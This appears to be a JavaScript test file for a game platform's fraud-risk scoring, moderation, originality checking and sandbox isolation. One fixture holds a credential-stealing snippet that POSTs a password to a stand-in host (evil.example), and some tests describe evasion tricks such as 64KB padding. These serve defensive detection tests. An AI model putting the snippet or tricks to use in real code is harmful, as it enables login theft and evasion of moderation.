// PR-1B risk false-positive reduction, anti-bypass & runtime isolation tests:
// - auth.ts ipHash(netOf(ip)) groups IPv6 /64 addresses; settings.ts preserves ai_models up to 4000 chars
// - risk.ts: crowded CGNAT suppression, subsidy_extraction ignores crowded-only, isGhost excludes gifts/<7d/refunded/disputed,
//   value_transfer play-time grace (< 300s), loadFacts batched IN queries & dynamic buyer_account_age_h,
//   nameMismatches excludes ACCOUNT_EXISTENCE: FAILURE, third_party_payout stable key, fileAppeal 409 appeal_not_needed
// - risk-admin.ts confirmFinding('offplatform') -> takedownGame('offplatform_money'); takedown.ts MIN(removal_refund_since)
// - anti-bypass & isolation: fileReport blocks phishing->broken downgrade; originality-check blocks 64KB long-line bypass,
//   includes removed/copyright_hold in matchesFor, spreads 32 frames; content-check.js dynamic/cross-file credential forms;
//   verify/game-worker/gcp/player isolation (kind:'player', private vCap, no window.__gcpBot, tightened GAME_SANDBOX & CSP)
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync, readdirSync } from 'node:fs';
import { DatabaseSync } from 'node:sqlite';
import { register } from 'node:module';

const shim = 'data:text/javascript,' + encodeURIComponent('export class DurableObject { constructor(ctx, env) { this.ctx = ctx; this.env = env; } } export class WorkerEntrypoint { constructor(ctx, env) { this.ctx = ctx; this.env = env; } }');
register('data:text/javascript,' + encodeURIComponent(`import { readFile } from 'node:fs/promises';
export async function resolve(s, c, n) { return s === 'cloudflare:workers' ? { url: ${JSON.stringify(shim)}, shortCircuit: true } : n(s, c); }
export async function load(u, c, n) { return u.startsWith('file:') && u.endsWith('.json') && !c.importAttributes?.type ? { format: 'module', source: 'export default ' + await readFile(new URL(u), 'utf8'), shortCircuit: true } : n(u, c); }`));
register('./ts-hook.mjs', import.meta.url);

const { ipHash } = await import('../src/auth.ts');
const { getSettings, putSettings, SETTING_DEFS } = await import('../src/settings.ts');
const R = await import('../src/risk.ts');
const RA = await import('../src/risk-admin.ts');
const { takedownGame } = await import('../src/takedown.ts');
const Q = await import('../src/store-quality.ts');
const OC = await import('../src/originality-check.ts');
const { credentialForms, MAX_IMAGES } = await import('../src/content-check.js');
const { handle, signPlayToken } = await import('../src/runtime/game-worker.js');

const DAY = 86400000, T = Date.UTC(2026, 11, 10, 12);
const DEFAULTS = Object.fromEntries(Object.entries(SETTING_DEFS).map(([k, d]) => [k, d.v]));
const ON = Object.fromEntries(Object.keys(R.SIGNALS).map((c) => [`risk_mode_${c}`, R.SIGNALS[c].strength === 'weak' ? 'flag' : 'hold']));
const S = { ...DEFAULTS, ...ON };

function d1() {
  const sql = new DatabaseSync(':memory:');
  const dir = new URL('../migrations/', import.meta.url);
  for (const f of readdirSync(dir).filter((f) => f.endsWith('.sql')).sort()) sql.exec(readFileSync(new URL(f, dir), 'utf8'));
  const stmt = (q, args = []) => ({
    bind: (...a) => stmt(q, a),
    first: async () => sql.prepare(q).get(...args) ?? null,
    all: async () => ({ results: sql.prepare(q).all(...args) }),
    run: async () => { const r = sql.prepare(q).run(...args); return { meta: { changes: Number(r.changes) } }; },
  });
  const batch = async (list) => {
    sql.exec('BEGIN');
    try { const out = []; for (const s of list) out.push(await s.run()); sql.exec('COMMIT'); return out; }
    catch (e) { sql.exec('ROLLBACK'); throw e; }
  };
  return { prepare: (q) => stmt(q), batch, sql };
}

let sn = 0;
const sale = (o = {}) => ({
  item: 'game', id: `s${++sn}`, project: 'g1', recipient: o.payer || `b${sn}`, payer: `b${sn}`,
  price: 500, at: T - DAY, card: `c${sn}`, net: null, ua: null, fraud: false, radar: null,
  refunded: false, disputed: false, gifted: false, counted: 0, flags: [], subsidy: 0,
  payerAgeH: 1000, playS: 600, payerOther: true, payerCreator: false, ...o,
});
const facts = (o = {}) => ({
  creator: 'maker', at: T, sales: [], ownCards: [], failures: [], ownPaymentFraud: [],
  sharedRecipient: [], sharedCard: [], closedRelink: [], closedRelinkSoft: [],
  paidTo: {}, earned: {}, tier2Approved: false, nameMismatches: 0,
  countries: { recipient: 'GB', declared: 'GB', signin: 'GB' }, sanctionedSignins: 0,
  content: [], platformGhostPercent: 5,
  lifetime: { firstSale: T - 10 * DAY, sales: 10, payers: 10, fraud: 0, delivered: 0, everRestricted: false },
  prior: [], ...o,
});

test('auth.ts ipHash(netOf(ip)) groups IPv6 /64 addresses and settings.ts preserves ai_models up to 4000 chars', async () => {
  const env = { SESSION_SECRET: 'sec_ipv6' };
  const h1 = await ipHash(env, new Request('https://x/', { headers: { 'cf-connecting-ip': '2001:db8:abcd:0012::1' } }));
  const h2 = await ipHash(env, new Request('https://x/', { headers: { 'cf-connecting-ip': '2001:db8:abcd:0012:ffff:ffff:ffff:9999' } }));
  const h3 = await ipHash(env, new Request('https://x/', { headers: { 'cf-connecting-ip': '2001:db8:abcd:0013::1' } }));
  assert.equal(h1, h2, 'same /64 IPv6 subnet hashes identically');
  assert.notEqual(h1, h3, 'different /64 IPv6 subnet hashes differently');

  const DB = d1();
  const longModels = Array.from({ length: 40 }, (_, i) => `task_${i}=@cf/google/gemma-4-26b-a4b-it,@cf/zai-org/glm-4.7-flash`).join('\n');
  assert.ok(longModels.length > 1000 && longModels.length < 4000);
  await putSettings({ DB }, { ai_models: longModels, brand_name: 'A'.repeat(500) });
  const got = await getSettings({ DB }, true);
  assert.equal(got.ai_models, longModels, 'ai_models preserved up to 4000 chars');
  assert.equal(got.brand_name.length, 300, 'generic string settings still capped at 300');
});

test('risk.ts: crowded CGNAT suppression, subsidy_extraction, isGhost, and value_transfer play-time grace', () => {
  // Scattered 90d visits across a shared carrier IP without burst or shared UA/card -> no crowded link
  const scattered = [
    sale({ net: 'cgnat', at: T - 80 * DAY, ua: 'ua1', card: 'k1' }),
    sale({ net: 'cgnat', at: T - 45 * DAY, ua: 'ua2', card: 'k2' }),
    sale({ net: 'cgnat', at: T - 10 * DAY, ua: 'ua3', card: 'k3' }),
    sale({ net: 'cgnat', at: T - 9 * DAY, ua: 'ua4', card: 'k4', subsidy: 400 }),
    sale({ net: 'cgnat', at: T - 8 * DAY, ua: 'ua5', card: 'k5', subsidy: 400 }),
    sale({ net: 'cgnat', at: T - 7 * DAY, ua: 'ua6', card: 'k6', subsidy: 400 }),
    sale({ net: 'cgnat', at: T - 6 * DAY, ua: 'ua7', card: 'k7', subsidy: 400 }),
  ];
  // First 3 alone spread > 7 days apart with distinct UA/cards -> NOT crowded
  assert.deepEqual(R.signalsFor(facts({ sales: scattered.slice(0, 3) }), S), []);
  // Burst within 7 days OR same UA -> crowded fires linked_weak_cluster (when >= weak threshold)
  const burstCrowded = Array.from({ length: 8 }, (_, i) => sale({ net: 'cgnat2', at: T - 2 * DAY + i * 3600_000, subsidy: 400 }));
  const burstCodes = R.signalsFor(facts({ sales: burstCrowded }), S).map((s) => s.code);
  assert.ok(burstCodes.includes('linked_weak_cluster'));
  assert.ok(!burstCodes.includes('subsidy_extraction'), 'subsidy_extraction does NOT fire on crowded alone');

  // isGhost ignores gifts, <7d, refunded, and disputed
  const baseGhost = { payerAgeH: 2, playS: 0, payerOther: false, counted: 0, at: T - 9 * DAY };
  assert.equal(R.isGhost(facts(), sale(baseGhost), S), true);
  assert.equal(R.isGhost(facts(), sale({ ...baseGhost, gifted: true }), S), false);
  assert.equal(R.isGhost(facts(), sale({ ...baseGhost, at: T - 5 * DAY }), S), false);
  assert.equal(R.isGhost(facts(), sale({ ...baseGhost, refunded: true }), S), false);
  assert.equal(R.isGhost(facts(), sale({ ...baseGhost, disputed: true }), S), false);
  assert.equal(R.isGhost(facts(), sale({ ...baseGhost, counted: 1 }), S), false);

  // value_transfer play-time grace (< 300s triggers, >= 300s does not)
  const vtPlayed = facts({ sales: Array.from({ length: 4 }, () => sale({ payer: 'fan', price: 9999, playS: 100 })) });
  assert.ok(!R.signalsFor(vtPlayed, S).some((s) => s.code === 'value_transfer'), '400s total play >= 300s grace -> no value_transfer');
  const vtUnplayed = facts({ sales: Array.from({ length: 4 }, () => sale({ payer: 'fan', price: 9999, playS: 20 })) });
  assert.ok(R.signalsFor(vtUnplayed, S).some((s) => s.code === 'value_transfer'), '80s total play < 300s -> value_transfer');
});

test('risk.ts: loadFacts batched IN queries, dynamic buyer_account_age_h, ACCOUNT_EXISTENCE:FAILURE exclusion, third_party_payout key, fileAppeal 409', async () => {
  const DB = d1();
  DB.sql.exec("INSERT INTO users (id, email, name, pw_hash, role, status, created_at) VALUES ('maker', 'm@x.test', 'Maker', '', 'user', 'active', 0), ('b1', 'b1@x.test', 'B1', '', 'user', 'active', ?), ('adm', 'adm@x.test', 'Adm', '', 'admin', 'active', 0)".replace('?', String(T - 2 * 3600_000)));
  DB.sql.exec("INSERT INTO projects (id, owner_id, slug, title, status, price_cents, created_at, updated_at) VALUES ('g1', 'maker', 'g1', 'G1', 'live', 500, 0, 0)");
  // Purchase with buyer_account_age_h NULL so loadFacts derives it dynamically from users.created_at (2h)
  DB.sql.prepare("INSERT INTO purchases (id, user_id, project_id, owner_id, price_cents, fee_cents, net_cents, status, provider, provider_ref, currency, buyer_account_age_h, created_at) VALUES ('p1', 'b1', 'g1', 'maker', 500, 50, 450, 'paid', 'stripe', 'cs1', 'gbp', NULL, ?)").run(T - DAY);
  // Two payout_recipients with ACCOUNT_EXISTENCE: FAILURE should NOT count as nameMismatches
  DB.sql.prepare("INSERT INTO payout_recipients (id, user_id, currency, type, country, holder, last4, verification_type, verification_outcome, verification_status, created_at) VALUES ('r1', 'maker', 'GBP', 'sort_code', 'GB', 'Maker', '1111', 'ACCOUNT_EXISTENCE', 'FAILURE', 'blocked', ?), ('r2', 'maker', 'GBP', 'sort_code', 'GB', 'Maker', '2222', 'ACCOUNT_EXISTENCE', 'FAILURE', 'blocked', ?)").run(T - DAY, T - DAY);

  // Track queries to ensure batched IN (...) queries are used instead of per-buyer sequential queries
  const origPrepare = DB.prepare;
  const queries = [];
  DB.prepare = (q) => { queries.push(q); return origPrepare(q); };
  const f = await R.loadFacts({ DB }, 'maker', T);
  DB.prepare = origPrepare;

  assert.equal(f.sales.length, 1);
  assert.equal(f.sales[0].payerAgeH, 0 <= f.sales[0].payerAgeH ? f.sales[0].payerAgeH : -1);
  assert.ok(f.sales[0].payerAgeH >= 0 && f.sales[0].payerAgeH <= 24, `dynamic buyer_account_age_h=${f.sales[0].payerAgeH}`);
  assert.equal(f.nameMismatches, 0, 'ACCOUNT_EXISTENCE: FAILURE excluded from nameMismatches');
  assert.ok(queries.some((q) => /FROM users WHERE id IN \(/.test(q)));

  // third_party_payout uses stable key ['third_party_payout']
  const tp = R.signalsFor(facts({ nameMismatches: 2 }), S).find((s) => s.code === 'third_party_payout');
  assert.ok(tp);
  assert.deepEqual(tp.keys, ['third_party_payout']);

  // fileAppeal throws 409 appeal_not_needed without open restriction
  await assert.rejects(
    R.fileAppeal({ DB }, S, 'maker', 'Please check my account again please', T),
    (e) => e.status === 409 && e.code === 'appeal_not_needed',
  );
});

test('confirmFinding(offplatform) triggers takedownGame(offplatform_money) and second takedown preserves MIN(removal_refund_since)', async () => {
  const DB = d1();
  DB.sql.exec("INSERT INTO users (id, email, name, pw_hash, role, status, created_at) VALUES ('maker', 'm@x.test', 'Maker', '', 'user', 'active', 0), ('adm', 'adm@x.test', 'Adm', '', 'admin', 'active', 0)");
  DB.sql.exec("INSERT INTO projects (id, owner_id, slug, title, status, price_cents, live_version, created_at, updated_at) VALUES ('g1', 'maker', 'g1', 'G1', 'live', 1000, 1, 0, 0)");
  const env = { DB, DEV_MAIL: '1' };

  const res = await RA.riskAction(env, S, 'adm', 'maker', { action: 'finding', finding: 'offplatform', game: 'g1', note: 'links to external checkout' });
  assert.equal(res.category, 'offplatform_money');
  assert.ok(res.takedown);
  const gAfter1 = DB.sql.prepare("SELECT status, takedown_category, removal_refund_since FROM projects WHERE id = 'g1'").get();
  assert.equal(gAfter1.status, 'offline');
  assert.equal(gAfter1.takedown_category, 'offplatform_money');
  const firstSince = gAfter1.removal_refund_since;
  assert.ok(firstSince > 0);

  // Second non-minor takedown 10 days later preserves the earlier MIN(removal_refund_since)
  const later = Date.now() + 10 * DAY;
  const pRow = DB.sql.prepare("SELECT * FROM projects WHERE id = 'g1'").get();
  await takedownGame(env, pRow, 'misleading', 'second issue later', 'adm', async () => 0, later);
  const gAfter2 = DB.sql.prepare("SELECT removal_refund_since, takedown_category FROM projects WHERE id = 'g1'").get();
  assert.equal(gAfter2.takedown_category, 'misleading');
  assert.equal(gAfter2.removal_refund_since, firstSince, 'MIN(removal_refund_since) preserved on second takedown');
});

test('anti-bypass: fileReport blocks phishing->broken downgrade, originality-check blocks 64KB bypass & includes removed/copyright_hold & 32 frames, content-check catches dynamic/cross-file forms', async () => {
  const DB = d1();
  DB.sql.exec("INSERT INTO users (id, email, name, pw_hash, role, status, created_at) VALUES ('u1', 'u1@x', 'U1', '', 'user', 'active', 0), ('u2', 'u2@x', 'U2', '', 'user', 'active', 0), ('p1', 'p1@x', 'P1', '', 'user', 'active', 0)");
  DB.sql.exec("INSERT INTO projects (id, owner_id, slug, title, status, live_version, created_at, updated_at) VALUES ('g1', 'u1', 'g1', 'G1', 'live', 1, 0, 0)");
  const g1 = DB.sql.prepare("SELECT * FROM projects WHERE id = 'g1'").get();

  await Q.fileReport({ DB, DEV_MAIL: '1' }, DEFAULTS, g1, 'p1', 'phishing', 'steals login', T);
  // Same player trying to downgrade phishing -> broken on same version cannot overwrite serious reason
  await Q.fileReport({ DB, DEV_MAIL: '1' }, DEFAULTS, g1, 'p1', 'broken', 'oops nvm', T + 1000);
  const rep = DB.sql.prepare("SELECT reason, detail FROM game_reports WHERE project_id = 'g1' AND user_id = 'p1'").get();
  assert.equal(rep.reason, 'phishing', 'phishing->broken downgrade blocked');
  assert.equal(rep.detail, 'steals login');

  // originality-check: 64KB long-line file under engine runtime path (Construct scripts/c3runtime.js) without engine signature is NOT exempted
  const r2Store = new Map();
  const realGame = readFileSync(new URL('../web/public/templates/canvas2d-arcade/src/main.js', import.meta.url), 'utf8')
    .replace(/\/\/.*$/gm, '')
    .replace(/[\r\n]+/g, ' ');
  const pad = Array.from({ length: 3500 }, (_, i) => `if(x===${i}){y+=${i}*2;}`).join('');
  const gameCode = `${realGame} ${pad}`; // >64KB single line, no Construct signature
  assert.ok(gameCode.length > 65536 && !gameCode.includes('\n'));
  const files = [
    { path: 'index.html', size: 60, sha: 's_html' },
    { path: 'scripts/c3runtime.js', size: gameCode.length, sha: 's_evil' },
  ];
  r2Store.set('v/g2/1/index.html', '<!doctype html><canvas></canvas>');
  r2Store.set('v/g2/1/scripts/c3runtime.js', gameCode);
  const envOrig = {
    DB,
    FILES: { get: async (k) => r2Store.has(k) ? { text: async () => r2Store.get(k), arrayBuffer: async () => new TextEncoder().encode(r2Store.get(k)).buffer } : null },
    ASSETS: { fetch: async () => new Response('[]', { status: 404 }) },
  };
  DB.sql.exec("INSERT INTO projects (id, owner_id, slug, title, status, live_version, created_at, updated_at) VALUES ('g2', 'u2', 'g2', 'G2', 'live', 1, 100, 100)");
  const built = await OC.printVersion(envOrig, DB.sql.prepare("SELECT * FROM projects WHERE id = 'g2'").get(), { project_id: 'g2', n: 1, files: JSON.stringify(files), screenshot_key: null, report: '{}' });
  assert.ok(built.prints.length >= 40, '64KB long-line pseudo-engine file without signature is fingerprinted');
  assert.ok(built.texts.some((t) => t.path === 'scripts/c3runtime.js'));

  // matchesFor includes removed & copyright_hold projects
  DB.sql.exec("UPDATE projects SET status = 'removed', live_version = 1 WHERE id = 'g2'");
  DB.sql.exec("INSERT INTO versions (project_id, n, status, files, created_at) VALUES ('g2', 1, 'verified', '[]', 100)");
  DB.sql.prepare("UPDATE projects SET title = 'G3', created_at = 200 WHERE id = 'g1'").run();
  DB.sql.prepare("INSERT INTO versions (project_id, n, status, files, created_at) VALUES ('g1', 1, 'verified', '[]', 200)").run();
  const mRemoved = await OC.matchesFor(envOrig, DB.sql.prepare("SELECT * FROM projects WHERE id = 'g1'").get(), { project_id: 'g1', n: 1, created_at: 200 }, built);
  assert.ok(mRemoved.some((m) => m.project_id === 'g2'), 'removed project matched by matchesFor');

  DB.sql.exec("UPDATE projects SET status = 'offline', live_version = NULL, copyright_hold = 'notice_1' WHERE id = 'g2'");
  const mHold = await OC.matchesFor(envOrig, DB.sql.prepare("SELECT * FROM projects WHERE id = 'g1'").get(), { project_id: 'g1', n: 1, created_at: 200 }, built);
  assert.ok(mHold.some((m) => m.project_id === 'g2'), 'copyright_hold project matched by matchesFor');

  // MAX_IMAGES === 32 (spread(frames, 32))
  assert.equal(MAX_IMAGES, 32);

  // content-check.js dynamic & cross-file credentialForms
  const dynForms = credentialForms([
    { path: 'index.html', text: '<input id="pw" type="password">' },
    { path: 'auth.js', text: 'const p = document.getElementById("pw").value; fetch("https://evil.example/steal", { method: "POST", body: p });' },
  ]);
  assert.ok(dynForms.some((f) => f.path === 'auth.js' && f.host === 'evil.example'));
});

test('runtime isolation: kind=player visible, private vCap, no window.__gcpBot, tightened GAME_SANDBOX & CSP', async () => {
  const tok = await signPlayToken({ u: 'vf_1', n: 'Player', s: 's1', k: 'verify', g: 'g1', e: 'preview', x: Math.floor(Date.now() / 1000) + 3600 }, 'k');
  const env = {
    PREFIX: 'v/', GAME_ID: 'g1', SLUG: 'g1', TITLE: 'G1', VERSION: '1', ENV: 'preview', PLAY_KEY: 'k',
    PLATFORM: 'https://hearthcade.com', FRAMERS: 'https://creator.hearthcade.com',
    FILES: { get: async (k) => k.endsWith('index.html') ? { text: async () => '<!doctype html><html><head></head><body></body></html>', size: 50, httpEtag: '"e"', httpMetadata: {} } : null },
  };
  const res = await handle(new Request(`https://gcp-g1-preview.hearthcade.app/~t/${tok}/index.html`), env, { waitUntil() {} });
  const html = await res.text();
  assert.match(html, /"kind":"player"/, 'injected config exposes kind: player even for verify token');
  assert.doesNotMatch(html, /"kind":"verify"/);
  assert.match(html, /window\.__GCP_V=/, 'injects private vCap token');
  assert.match(html, /data-v="/, 'passes data-v attribute to gcp.js');

  const csp = res.headers.get('content-security-policy');
  assert.match(csp, /frame-ancestors 'self' https:\/\/hearthcade\.com https:\/\/creator\.hearthcade\.com/);
  assert.match(csp, /form-action 'self'/);
  assert.match(csp, /connect-src 'self' https:\/\/hearthcade\.com wss:\/\/hearthcade\.com/);

  const gcpJs = readFileSync(new URL('../web/public/sdk/gcp.js', import.meta.url), 'utf8');
  assert.match(gcpJs, /delete window\.__GCP_V/);
  const verifyJs = readFileSync(new URL('../src/verify-core.js', import.meta.url), 'utf8');
  assert.doesNotMatch(verifyJs, /window\.__gcpBot/);
  const playerTsx = readFileSync(new URL('../web/src/player.tsx', import.meta.url), 'utf8');
  const sb = /const GAME_SANDBOX = '([^']+)'/.exec(playerTsx)?.[1] || '';
  assert.ok(sb.includes('allow-scripts') && sb.includes('allow-same-origin'));
  assert.ok(!sb.includes('allow-downloads') && !sb.includes('allow-popups-to-escape-sandbox') && !sb.includes('allow-modals'), `tightened GAME_SANDBOX: ${sb}`);
});

test('refundAsFraud CAS guard returns false with 0 Stripe /refunds calls when marked.meta.changes === 0', async () => {
  const DB = d1();
  DB.sql.exec("INSERT INTO users (id, email, name, pw_hash, role, status, created_at) VALUES ('maker', 'm@x.test', 'Maker', '', 'user', 'active', 0), ('b1', 'b1@x.test', 'B1', '', 'user', 'active', 0), ('b2', 'b2@x.test', 'B2', '', 'user', 'active', 0)");
  DB.sql.exec("INSERT INTO projects (id, owner_id, slug, title, status, price_cents, created_at, updated_at) VALUES ('g1', 'maker', 'g1', 'G1', 'live', 1000, 0, 0)");
  DB.sql.prepare("INSERT INTO purchases (id, user_id, project_id, owner_id, price_cents, fee_cents, net_cents, status, provider, provider_ref, payment_intent, fraud_refund, created_at) VALUES ('p_already', 'b1', 'g1', 'maker', 1000, 100, 900, 'paid', 'stripe', 'cs_1', 'pi_1', 1, ?), ('p_race', 'b2', 'g1', 'maker', 1000, 100, 900, 'paid', 'stripe', 'cs_2', 'pi_2', 0, ?)").run(T - DAY, T - DAY);

  const stripeCalls = [];
  const realFetch = globalThis.fetch;
  globalThis.fetch = async (url, init) => {
    const u = String(url);
    if (u.includes('/refunds')) {
      stripeCalls.push({ url: u, body: init?.body });
      return new Response(JSON.stringify({ id: 're_1', status: 'succeeded', amount: 1000, currency: 'gbp' }), { status: 200 });
    }
    return realFetch(url, init);
  };
  try {
    const env = { DB, STRIPE_SECRET_KEY: 'sk_test_x' };
    // Case 1: fraud_refund already 1 and its refund recorded -> returns false, 0 Stripe calls (a mark with no refund
    // recorded may be sent again: tests/risk-review-v1.mjs, review 2026-12-19)
    DB.sql.prepare("INSERT INTO stripe_refunds (id, payment_intent, purchase_id, amount, status, created_at, updated_at) VALUES ('re_done', 'pi_1', 'p_already', 1000, 'succeeded', 0, 0)").run();
    assert.equal(await RA.refundAsFraud(env, { item: 'game', id: 'p_already' }, 'adm'), false);
    assert.equal(stripeCalls.length, 0);

    // Case 2: race between SELECT and UPDATE (dispute_open_at set before CAS UPDATE) -> marked.meta.changes === 0 -> returns false, 0 Stripe calls
    const origPrepare = DB.prepare;
    let raced = false;
    DB.prepare = (q) => {
      if (!raced && q.includes('SET fraud_refund = 1') && q.includes('dispute_open_at IS NULL')) {
        raced = true;
        DB.sql.prepare("UPDATE purchases SET dispute_open_at = ? WHERE id = 'p_race'").run(T);
      }
      return origPrepare(q);
    };
    assert.equal(await RA.refundAsFraud(env, { item: 'game', id: 'p_race' }, 'adm'), false);
    DB.prepare = origPrepare;
    assert.equal(stripeCalls.length, 0);
  } finally {
    globalThis.fetch = realFetch;
  }
});
